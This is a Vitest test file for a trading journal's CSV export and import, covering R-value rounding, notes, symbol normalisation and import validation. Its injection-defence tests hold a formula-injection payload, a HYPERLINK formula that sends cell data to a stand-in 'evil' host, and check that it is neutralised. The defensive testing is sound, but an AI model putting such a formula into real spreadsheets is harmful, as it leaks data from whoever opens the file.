import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { makeTrade } from '@/test/factories';
import { notesHtmlToText, parseCsvReport, parseTradesCsv, sampleCsv, tradesToCsv } from './csv';
import { setTodayForTesting } from './today';

// 注入固定「今天」（2026-07-04）讓測試具確定性。
beforeAll(() => setTodayForTesting(new Date(2026, 6, 4)));
afterAll(() => setTodayForTesting(null));

describe('tradesToCsv', () => {
  it('emits the expected header and a row per trade', () => {
    // R 欄現算（2026-07 改版：pnl ÷ averageLoss）：97.5 ÷ 100 = 0.975 → 四捨五入 0.98。
    const csv = tradesToCsv(
      [makeTrade({ date: '2026-07-05', sym: 'AAPL', entry: 100.5, exit: 110.25, qty: 10, pnl: 97.5, tags: ['breakout', 'news'] })],
      undefined,
      100,
    );
    const lines = csv.split('\n');
    expect(lines[0]).toBe('Date,Symbol,Side,Entry,Exit,Qty,PnL,R,Charges,Tags,AccountId,OpenedAt,ClosedAt,TradeNotes,PnLSource,Notes');
    expect(lines[1]).toBe('2026-07-05,AAPL,Long,100.50,110.25,10,97.50,0.98,,breakout; news,a1,,,,legacy,');
  });

  it('emits charges when present', () => {
    const csv = tradesToCsv([makeTrade({ date: '2026-07-05', sym: 'MNQ', charges: 1.24 })]);
    expect(csv.split('\n')[1].split(',')[8]).toBe('1.24');
  });

  it('匯出的數字不把小額虧損或接近區間上限的 R 捨入到不同組', () => {
    const trades = [-0.01, 0, 49.99, 50, 97.5, -97.5].map((pnl) => makeTrade({ pnl }));
    const r = tradesToCsv(trades, undefined, 100).split('\n').slice(1).map((line) => line.split(',')[7]);
    expect(r).toEqual(['-0.0001', '0.00', '0.4999', '0.50', '0.98', '-0.98']);
    const small = tradesToCsv([makeTrade({ pnl: 499999.99 })], undefined, 1000000);
    expect(Number(small.split('\n')[1].split(',')[7])).toBe(0.49999999);
  });

  it('R 欄在 averageLoss 為 null（尚無虧損交易）時留空，不得除以 0 或編造數字', () => {
    const csv = tradesToCsv([makeTrade({ pnl: 97.5 })], undefined, null);
    expect(csv.split('\n')[1].split(',')[7]).toBe('');
  });

  it('emits journal notes as plain text, keyed by trade id', () => {
    const trade = makeTrade({ id: '77', accountId: 'acc1', sym: 'MNQ', date: '2026-07-05' });
    const notes = new Map([['77', '<div>Held the runner.</div><div>Sized right.</div>']]);
    const csv = tradesToCsv([trade], notes);
    // 不能用 split('\n')[1] 取列——notes 是帶引號的多行欄位，換行在引號內。
    expect(csv).toContain('"Held the runner.\nSized right."');
  });

  it('each trade gets its own note, even for same-day same-symbol trades', () => {
    const a = makeTrade({ id: '1', sym: 'MNQ', date: '2026-07-05' });
    const b = makeTrade({ id: '2', sym: 'MNQ', date: '2026-07-05' });
    const c = makeTrade({ id: '3', sym: 'MNQ', date: '2026-07-05' }); // 沒有筆記
    const csv = tradesToCsv([a, b, c], new Map([['1', '<p>first</p>'], ['2', '<p>second</p>']]));
    const rows = csv.split('\n').slice(1);
    expect(rows).toHaveLength(3);
    expect(rows[0].endsWith(',first')).toBe(true);
    expect(rows[1].endsWith(',second')).toBe(true);
    expect(rows[2].endsWith(',')).toBe(true);
  });

  it('ignores a note keyed by the legacy account-symbol-date key', () => {
    const trade = makeTrade({ id: '1', accountId: 'acc1', sym: 'MNQ', date: '2026-07-05' });
    const csv = tradesToCsv([trade], new Map([['acc1-MNQ-2026-07-05', '<p>legacy</p>']]));
    expect(csv.split('\n')[1].endsWith(',')).toBe(true);
  });
});

describe('CSV 注入防護', () => {
  // Excel／Sheets 會對 = + - @ 開頭的儲存格求值。symbol 與 tag 都是使用者自由輸入，
  // 匯出檔一旦分享出去，開檔的人就會執行寫在別人資料裡的公式。
  it('neutralises formula-leading symbols and tags', () => {
    const csv = tradesToCsv([
      makeTrade({ sym: '=HYPERLINK("http://evil/?x="&A1,"click")', tags: ['@SUM(A1:A9)'] }),
    ]);
    const row = csv.split('\n')[1];
    expect(row).toContain(`"'=HYPERLINK(""http://evil/?x=""&A1,""click"")"`);
    expect(row).toContain(`'@SUM(A1:A9)`);
  });

  it('neutralises formula-leading notes', () => {
    const trade = makeTrade({ id: '9', accountId: 'a', sym: 'ES', date: '2026-07-05' });
    const csv = tradesToCsv([trade], new Map([['9', '+1+1']]));
    expect(csv.split('\n')[1]).toContain(`'+1+1`);
  });

  it('leaves negative numbers alone (中和數值欄會讓 Excel 整欄變文字)', () => {
    // averageLoss=82.3：-123.45 ÷ 82.3 = -1.5 整（82.3 × 1.5 = 123.45）。
    const csv = tradesToCsv([makeTrade({ pnl: -123.45, charges: -2 })], undefined, 82.3);
    const cols = csv.split('\n')[1].split(',');
    expect(cols[6]).toBe('-123.45');
    expect(cols[7]).toBe('-1.50');
    expect(cols[8]).toBe('-2.00');
  });

  it('round-trips the neutralising quote away on import', () => {
    const sym = '=CMD';
    const [input] = parseTradesCsv(tradesToCsv([makeTrade({ sym, tags: ['-x'] })]));
    expect(input.sym).toBe('=CMD');
    expect(input.tags).toEqual(['-x']);
  });
});

describe('notesHtmlToText', () => {
  it('replaces embedded screenshots with a visible marker rather than dropping them', () => {
    // 靜默丟掉圖片會讓使用者以為備份是完整的。
    const text = notesHtmlToText('<div>before<img src="data:image/jpeg;base64,AAAA">after</div>');
    expect(text).toBe('before [image] after');
  });

  it('decodes entities and collapses whitespace', () => {
    expect(notesHtmlToText('<p>a &amp; b</p><p>c</p>')).toBe('a & b\nc');
  });

  it('returns empty string for null/undefined/empty', () => {
    expect(notesHtmlToText(null)).toBe('');
    expect(notesHtmlToText(undefined)).toBe('');
    expect(notesHtmlToText('')).toBe('');
  });
});

describe('parseTradesCsv', () => {
  it('parses rows into trade inputs (day from date, tags split by ;)', () => {
    const csv = 'Date,Symbol,Side,Entry,Exit,Qty,PnL,R,Tags\n2026-07-08,tsla,Short,260.00,252.30,30,231,1.5,reversal; swing';
    const [input] = parseTradesCsv(csv);
    expect(input.sym).toBe('TSLA');
    expect(input.side).toBe('Short');
    expect(input.entry).toBe(260);
    expect(input.exit).toBe(252.3);
    expect(input.qty).toBe(30);
    expect(input.date).toBe('2026-07-08');
    expect(input.tags).toEqual(['reversal', 'swing']);
  });

  it('leaves strategies empty when empty', () => {
    const csv = 'Date,Symbol,Side,Entry,Exit,Qty,PnL,R,Tags\n2026-07-01,AAPL,Long,1,2,1,1,1,';
    expect(parseTradesCsv(csv)[0].tags).toEqual([]);
  });

  it('returns empty for header-only or blank input', () => {
    expect(parseTradesCsv('')).toEqual([]);
    expect(parseTradesCsv('Date,Symbol,Side,Entry,Exit,Qty,PnL,R,Tags')).toEqual([]);
  });
});

describe('parseTradesCsv（匯入代號轉正——與 lib/instruments.findInstrument 鏡射一致）', () => {
  const csvWithSymbol = (sym: string) =>
    `Date,Symbol,Side,Entry,Exit,Qty,PnL,R,Tags\n2026-07-08,${sym},Long,1,2,1,1,1,`;

  it.each([
    ['MNQU6', 'MNQ'], // 命中規格 → 存 canonical 代號
    ['mnqu6', 'MNQ'], // 大小寫不敏感
    ['MNQ 09-26', 'MNQ'], // 含空格的月份寫法（NinjaTrader）
    ['/MNQ', 'MNQ'], // thinkorswim 前綴
    ['MNQ', 'MNQ'], // 原本就是 canonical
    ['AAPL', 'AAPL'], // 對不到規格 → 保留原樣（非期貨，也不是幻覺 bug）
    ['MNQX', 'MNQX'], // 打錯字，不應被救成 MNQ
  ])('%s → %s', (raw, expected) => {
    const [input] = parseTradesCsv(csvWithSymbol(raw));
    expect(input.sym).toBe(expected);
  });
});

describe('CSV round-trip', () => {
  it('export → import preserves sym/side/qty/day/entry/exit/tags', () => {
    const trade = makeTrade({ date: '2026-07-12', sym: 'NVDA', side: 'Short', entry: 420.1, exit: 405.6, qty: 25, tags: ['trend'] });
    const [input] = parseTradesCsv(tradesToCsv([trade]));
    expect(input.sym).toBe('NVDA');
    expect(input.side).toBe('Short');
    expect(input.qty).toBe(25);
    expect(input.date).toBe('2026-07-12');
    expect(input.entry).toBe(420.1);
    expect(input.exit).toBe(405.6);
    expect(input.tags).toEqual(['trend']);
  });

  it('export → import preserves charges', () => {
    const [input] = parseTradesCsv(tradesToCsv([makeTrade({ charges: 4.5 })]));
    expect(input.charges).toBe(4.5);
  });

  it('a row whose notes contain commas and newlines still imports correctly', () => {
    // notes 進 CSV 後是帶引號、含換行的欄位；解析若沒處理好，整列會錯位。
    const trade = makeTrade({ id: '5', accountId: 'a', sym: 'ES', date: '2026-07-12', tags: ['trend'] });
    const notes = new Map([['5', '<p>line one, with comma</p><p>line two</p>']]);
    const [input] = parseTradesCsv(tradesToCsv([trade], notes));
    expect(input.sym).toBe('ES');
    expect(input.date).toBe('2026-07-12');
    expect(input.tags).toEqual(['trend']);
  });

  it('舊版 9 欄匯出檔仍能匯入，tags 不會被讀成 charges', () => {
    // 加 Charges 欄若沿用固定位置，舊檔的 Tags（第 9 欄）會被當成 Charges，資料靜默錯位。
    const legacy = 'Date,Symbol,Side,Entry,Exit,Qty,PnL,R,Tags\n2026-07-08,TSLA,Short,260.00,252.30,30,231.00,1.50,reversal; swing';
    const [input] = parseTradesCsv(legacy);
    expect(input.tags).toEqual(['reversal', 'swing']);
    expect(input.charges).toBeUndefined();
    expect(input.qty).toBe(30);
  });

  it('欄位順序被使用者調換過也照樣讀對（依欄名而非位置）', () => {
    const reordered = 'Symbol,Qty,Side,Date,Entry,Exit,Tags\nTSLA,7,Short,2026-07-08,260,252.3,swing';
    const [input] = parseTradesCsv(reordered);
    expect(input.sym).toBe('TSLA');
    expect(input.qty).toBe(7);
    expect(input.date).toBe('2026-07-08');
    expect(input.tags).toEqual(['swing']);
  });

  it('下載的範例檔可以直接匯入', () => {
    const inputs = parseTradesCsv(sampleCsv());
    expect(inputs).toHaveLength(2);
    expect(inputs[0].sym).toBe('MNQ');
    expect(inputs[0].charges).toBe(2.68);
  });
});

describe('sampleCsv', () => {
  it('has the header plus two example rows', () => {
    const lines = sampleCsv().split('\n');
    expect(lines[0]).toContain('Date,Symbol,Side');
    expect(lines).toHaveLength(3);
  });
});

describe('交易匯入預檢', () => {
  const header = 'Date,Symbol,Side,Entry,Exit,Qty,PnL,R,Charges,Tags,Notes';

  it('小寫 short 和零淨額保留，錯誤指向原始行號，含多行日記', () => {
    const report = parseCsvReport([
      '\uFEFF' + header,
      '2026-02-28,NQ,short,22346,22336.75,1,0,,5,news,"first',
      '2026-01-01,NQ,Long,1,2,1,3,,,,last"',
      '2026-02-30,NQ,Long,1,2,1,,,,,',
      '2026-02-28,NQ,SELL,1,2,1,,,,,',
      '2026-02-28,NQ,Long,1,2,0,,,,,',
      '2026-02-28,NQ,Long,1,2,1.5,,,,,',
      '2026-02-28,NQ,Long,1abc,2,1,,,,,',
      '2026-02-28,NQ,Long,1,2,1,NaN,,,,',
      '2026-02-28,NQ,Long,1,2,1,,,-1,,',
      '2026-02-28,NQ,Long,1,2,1,,,,,"unterminated',
    ].join('\r\n'));
    expect(report.rows).toHaveLength(1);
    expect(report.rows[0].input).toMatchObject({ side: 'Short', pnl: 0, charges: 5 });
    expect(report.rows[0].input.notes).toBeUndefined();
    expect(report.errors.map((error) => [error.line, error.reason])).toEqual([
      [4, 'date'], [5, 'side'], [6, 'qty'], [7, 'qty'], [8, 'price'], [9, 'pnl'], [10, 'charges'], [11, 'row'],
    ]);
  });

  it.each([
    ['6E', 1.1, 1.10005, 6.25], ['M6E', 1.1, 1.1001, 1.25],
    ['SI', 30, 30.005, 25], ['SIL', 30, 30.005, 5],
  ] as const)('保留 %s 正反方向價格、來源、原始時刻、備註與標籤', (sym, entry, exit, gross) => {
    for (const side of ['Short', 'Long'] as const) {
      const data = { sym, side, entry, exit, qty: 1, pnl: side === 'Short' ? -gross : gross,
        notes: '=有 "引號", 另有逗號', tags: ['one', 'two'], charges: 0, pnlSource: 'calculated' as const,
        openedAt: '2026-02-28T23:59:59.123+08:00', closedAt: '2026-03-01T00:02:01+08:00' };
      const trade = makeTrade({ ...data, accountId: '@acct1', date: '2026-02-28' });
      const csv = tradesToCsv([trade], new Map([[trade.id, '<p>日記獨立</p>']]));
      expect(csv).toContain("'@acct1");
      expect(csv).toContain("'=有");
      const report = parseCsvReport(csv);
      expect(report.errors).toEqual([]);
      expect(report.rows[0]).toMatchObject({ source: '@acct1', input: data });
    }
  });

  it('拒絕重複欄名、非法時間和超過 8 位小數的報價', () => {
    expect(parseCsvReport(header + ',Qty\n2026-07-08,x,long,1,2,1,,,,,,2').errors[0].reason).toBe('header');
    for (const time of ['2026-02-30T05:16:00Z', '2026-02-20T24:00:00Z', '2026-02-20']) {
      expect(parseCsvReport(header + ',OpenedAt\n2026-02-20,x,long,1,2,1,,,,,,' + time).errors[0].reason).toBe('time');
    }
    expect(parseTradesCsv(header + '\n2026-02-20,x,long,1.000000001,2,1,,,,,')).toEqual([]);
  });
});

describe('複合標籤與文字往返', () => {
  it('標籤含分號、換行或保留空格時明示以陣列存放；其他列仍可直接閱讀，原始備註保留單引號', () => {
    const tags = ['開盤;順勢', '技術,大盤', "'=spread", '  保留  ', '多行\n標籤', '「a」"b"'];
    const raw = tradesToCsv([
      makeTrade({ tags, notes: "'=literal" }),
      makeTrade({ tags: ['追蹤', '正常'], notes: "''+原文" }),
    ]);
    expect(raw.split('\n')[0]).toMatch(/,TagFormat$/);
    expect(raw).toContain('追蹤; 正常');
    const { rows, errors } = parseCsvReport(raw);
    expect(errors).toEqual([]);
    expect(rows.map(({ input }) => [input.tags, input.notes])).toEqual([
      [tags, "'=literal"], [['追蹤', '正常'], "''+原文"],
    ]);
  });

  it('一般標籤維持原本的匯出欄位，前導空白與公式標記仍以純文字儲存', () => {
    const csv = tradesToCsv([makeTrade({ tags: ["'=trace"], notes: '  =literal' })]);
    expect(csv.split('\n')[0]).not.toContain('TagFormat');
    expect(csv).toContain("'  =literal");
    expect(parseTradesCsv(csv)[0]).toMatchObject({ tags: ["'=trace"], notes: '  =literal' });
  });

  it('只有明示為 JSON 的 Tags 按陣列解析，格式不明、錯誤或空標籤應指向該行', () => {
    const input = [
      'Date,Symbol,Side,Entry,Exit,Qty,Tags,TagFormat',
      ...['[1],JSON', 'not-json,json', 'ok,unknown', '[],', '"[""""]",json', '[],json'].map((raw) =>
        '2026-12-20,MNQ,short,100,99,1,' + raw),
    ].join('\n');
    const { rows, errors } = parseCsvReport(input);
    expect(rows.map((row) => row.input.tags)).toEqual([['[]']]);
    expect(errors).toEqual([2, 3, 4, 6, 7].map((line) => ({ line, reason: 'tags' })));
  });
});
it('拒絕超出資料庫持倉分鐘數與 UTC 時間範圍的列，不連帶跳過其他紀錄', () => {
  const input = ['Date,Symbol,Side,Entry,Exit,Qty,OpenedAt,ClosedAt',
    '2026-11-03,ES,Long,1,2,1,2000-01-01T12:00:00Z,9999-12-31T13:00:00Z',
    '2026-11-03,ES,Long,1,2,1,,9999-12-31T23:00:00-08:00',
    '2026-11-03,ES,Long,1,2,1,0001-01-01T00:00:00+08:00,',
    '2026-11-03,ES,Long,1,2,1,2026-11-03T01:23:45.123456Z,',
  ].join('\n');
  const { rows, errors } = parseCsvReport(input);
  expect(errors).toEqual([2, 3, 4].map((line) => ({ line, reason: 'time' })));
  expect(rows.map(({ line }) => line)).toEqual([5]);
});
